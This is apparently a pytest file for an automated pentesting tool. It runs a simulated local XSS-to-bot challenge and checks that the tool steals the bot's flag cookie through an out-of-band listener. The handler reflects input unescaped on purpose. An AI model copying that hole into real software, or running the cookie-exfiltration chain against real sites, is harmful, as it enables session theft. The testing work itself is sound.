"""End-to-end XSS-exfil chain against a simulated XSS-to-bot challenge.

Mirrors the Dreamhack pattern: a /vuln page reflects input, and POSTing a URL to /report
makes a headless *bot* (holding the flag in its cookie) visit it. SAGE only submits the
malicious URL; the bot's browser executes the payload and beacons its cookie to SAGE's OOB
listener, where the flag is recovered. Skips when playwright is unavailable.
"""

from __future__ import annotations

from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
import threading
import time
from urllib.parse import parse_qs, urlparse

import pytest

pytest.importorskip("playwright")

from sage.core.confirmation import confirm_findings  # noqa: E402
from sage.core.oob_payloads import build_oob_findings  # noqa: E402
from sage.execution.http_runner import HTTPRunner  # noqa: E402
from sage.execution.oob_collaborator import OOBListener  # noqa: E402
from sage.memory.evidence_store import EvidenceStore  # noqa: E402

FLAG = "DH{s4ge_x55_exfil_chain}"


def _bot_visit(url: str, origin: str) -> None:
    from playwright.sync_api import sync_playwright

    with sync_playwright() as p:
        browser = p.chromium.launch(headless=True)
        try:
            context = browser.new_context()
            context.add_cookies([{"name": "flag", "value": FLAG, "url": origin}])
            page = context.new_page()
            page.goto(url, wait_until="load", timeout=10000)
            page.wait_for_timeout(400)
        finally:
            browser.close()


class _ChallengeHandler(BaseHTTPRequestHandler):
    def do_GET(self):  # noqa: N802
        parsed = urlparse(self.path)
        if parsed.path == "/vuln":
            param = (parse_qs(parsed.query).get("param") or [""])[0]
            body = f"<html><body>{param}</body></html>".encode()  # reflected, unescaped
        else:
            body = b"<html><body>submit a url to /report</body></html>"
        self._send(body)

    def do_POST(self):  # noqa: N802
        length = int(self.headers.get("Content-Length", 0) or 0)
        form = parse_qs(self.rfile.read(length).decode("utf-8", "ignore")) if length else {}
        url = (form.get("url") or [""])[0]
        origin = f"http://127.0.0.1:{self.server.server_address[1]}"
        if url:
            try:
                _bot_visit(url, origin)  # the victim bot visits with the flag cookie
            except Exception:
                pass
        self._send(b"reported")

    def _send(self, body: bytes) -> None:
        self.send_response(200)
        self.send_header("Content-Type", "text/html")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *args):
        return


@pytest.fixture()
def challenge():
    server = ThreadingHTTPServer(("127.0.0.1", 0), _ChallengeHandler)
    server.daemon_threads = True
    threading.Thread(target=server.serve_forever, daemon=True).start()
    host, port = server.server_address
    try:
        yield f"http://{host}:{port}"
    finally:
        server.shutdown()
        server.server_close()


def _tool():
    return {"runners": {"builtin": {"kind": "xss_exfil_probe"}}}


def test_xss_exfil_chain_captures_bot_flag(challenge):
    with OOBListener() as listener:
        runner = HTTPRunner()
        step = {
            "tool": "xss_exfil_probe",
            "target": challenge,
            "oob_base_url": listener.base_url,
            "params": {
                "vuln_url": f"{challenge}/vuln?param=x",
                "param": "param",
                "report_url": f"{challenge}/report",
                "report_param": "url",
                "report_method": "POST",
            },
        }
        result = runner.run(step, _tool())
        assert result["exit_code"] == 0
        probes = [o for o in result["observations"] if o["type"] == "oob_probe"]
        assert probes and probes[0]["family"] == "xss_exfil"
        token = probes[0]["token"]

        received: set[str] = set()
        for _ in range(30):
            received = listener.received_tokens([token])
            if received:
                break
            time.sleep(0.1)
        assert received, "the bot should have beaconed back to the collaborator"

        # The XSS is proven weaponizable, and the exfiltrated cookie carries the flag.
        assert any(f["vuln_class"] == "ReflectedXSS" for f in build_oob_findings(probes, received))
        exfiltrated = listener.exfil_for_token(token)
        assert any(FLAG in value for value in exfiltrated)


def test_exfiltrated_secret_confirms_flag_capture():
    ev = EvidenceStore()
    ev.add(
        step={"tool": "oob_correlation", "target": "http://t/"},
        result={"runner": "builtin", "exit_code": 0, "stdout": "", "stderr": ""},
        observations=[{"type": "secret", "value": f"flag={FLAG}", "confidence": 0.99}],
    )
    findings = {f["vuln_class"]: f for f in confirm_findings(ev)}
    assert "FlagCapture" in findings
    assert findings["FlagCapture"]["status"] == "confirmed"


def test_xss_exfil_auto_discovers_report_form(challenge):
    with OOBListener() as listener:
        runner = HTTPRunner()
        runner.known_forms[f"{challenge}/report"] = [
            {
                "action": f"{challenge}/report",
                "method": "POST",
                "fields": ["url"],
                "source_url": f"{challenge}/report",
            }
        ]
        result = runner.run(
            {
                "tool": "xss_exfil_probe",
                "target": challenge,
                "oob_base_url": listener.base_url,
                "params": {
                    "vuln_url": f"{challenge}/vuln?param=x",
                    "param": "param",
                    "auto_discover_report_form": True,
                },
            },
            _tool(),
        )
        probes = [observation for observation in result["observations"] if observation["type"] == "oob_probe"]
        assert probes
        token = probes[0]["token"]
        for _ in range(30):
            if listener.received_tokens([token]):
                break
            time.sleep(0.1)
        assert listener.received_tokens([token]) == {token}


def test_xss_exfil_skipped_without_listener(challenge):
    runner = HTTPRunner()
    step = {
        "tool": "xss_exfil_probe",
        "target": challenge,
        "params": {"vuln_url": f"{challenge}/vuln?param=x", "param": "param", "report_url": f"{challenge}/report"},
    }
    result = runner.run(step, _tool())
    assert result["exit_code"] == 0
    assert [o["type"] for o in result["observations"]] == ["probe_declined"]
    assert result["observations"][0]["reason"] == "no collaborator listener"
